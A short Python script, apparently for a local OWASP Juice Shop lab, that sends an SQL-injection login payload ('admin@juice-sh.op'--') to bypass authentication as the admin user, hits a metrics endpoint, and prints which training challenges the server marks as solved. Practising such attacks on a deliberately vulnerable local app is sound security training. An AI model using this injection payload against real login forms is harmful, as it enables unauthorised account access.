"""Juice probe localhost: login sqli + metrics, score via API."""
def main():
    import urllib.request,json
    base="http://127.0.0.1:3000"
    def post(p,o):
        req=urllib.request.Request(base+p,data=json.dumps(o).encode(),headers={"Content-Type":"application/json"})
        try: urllib.request.urlopen(req,timeout=5)
        except Exception: pass
    def get(p):
        try: urllib.request.urlopen(base+p,timeout=5)
        except Exception: pass
    post("/rest/user/login",{"email":"admin@juice-sh.op'--","password":"x"})
    get("/metrics")
    d=json.loads(urllib.request.urlopen(base+"/api/Challenges/").read())["data"]
    solved=[c["name"] for c in d if c.get("solved")]
    print(len(solved),"/118",solved)
if __name__=="__main__":
    main()
